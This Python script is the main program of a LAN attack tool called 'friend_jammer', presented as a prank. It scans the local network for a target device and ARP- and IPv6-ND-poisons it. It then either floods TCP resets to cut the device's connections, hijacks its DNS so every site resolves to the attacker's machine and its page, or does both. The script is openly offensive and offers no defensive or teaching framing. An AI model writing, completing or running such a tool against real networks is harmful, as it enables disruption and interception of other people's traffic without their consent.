#!/usr/bin/env python3
"""
friend_jammer.py — network pranks for your LAN (IPv4 + IPv6).

Scans the network, you pick a target, then choose an attack mode:
  1) RST flood     — reset all their TCP connections until Ctrl+C
  2) DNS takeover  — every site they visit resolves to US; plain-HTTP
                     traffic renders our page (HTTPS sites just fail)
  3) Both          — maximum chaos

Run with: sudo python3 friend_jammer.py
"""

import sys
import threading

from scapy.all import conf, sniff

from config import MODE_BOTH, MODE_RST, MODE_TAKEOVER
from state import state
import discovery
import attacker
import web_server


def choose_mode():
    print("\nChoose attack mode:")
    print("  1) RST flood     (kill their TCP connections)")
    print("  2) DNS takeover  (all DNS -> this Mac; HTTP shows our page,")
    print("                     HTTPS sites just fail)")
    print("  3) Both          (maximum chaos)")
    while True:
        c = input("[?] Mode [1/2/3]: ").strip()
        if c == "1":
            return MODE_RST
        if c == "2":
            return MODE_TAKEOVER
        if c == "3":
            return MODE_BOTH
        print("[!] Enter 1, 2 or 3.")


def main():
    conf.verb = 0

    discovery.find_our_ifaces()

    state.gw_ip = discovery.get_gateway_ip()
    if not state.gw_ip:
        sys.exit("[-] Couldn't determine default gateway.")
    state.gw_mac = discovery.get_mac(state.gw_ip)
    if not state.gw_mac:
        sys.exit(f"[-] Couldn't resolve gateway MAC for {state.gw_ip}.")
    print(f"[*] Gateway: {state.gw_ip} ({state.gw_mac})")

    state.gw_v6 = discovery.get_ipv6_gateway()
    if state.gw_v6:
        print(f"[*] IPv6 gateway: {state.gw_v6} (ND poisoning enabled)")
    else:
        print("[*] No IPv6 gateway found (IPv4 attack only)")

    target_ip, target_mac = discovery.list_targets()
    state.target_ip = target_ip
    state.target_mac = target_mac
    print(f"[*] Target:  {state.target_ip} ({state.target_mac})")

    state.attack_mode = choose_mode()

    if state.attack_mode in (MODE_TAKEOVER, MODE_BOTH):
        print(f"[*] DNS takeover: all names -> {state.my_ip} (this Mac)")
        threading.Thread(target=web_server.http_server, daemon=True).start()

    print("[*] Spoofing + attacking. Ctrl+C to stop.\n")

    attacker.start_spoofers()

    try:
        # NOTE: no BPF filter — this Scapy install can't compile libpcap
        # filters. Filtering happens in reset_handler (Python-side).
        sniff(prn=attacker.reset_handler, store=0)
    except KeyboardInterrupt:
        pass
    finally:
        state.running = False
        attacker.restore_arp()
        print("[+] Done. Their internet should recover in a few seconds.")


if __name__ == "__main__":
    main()
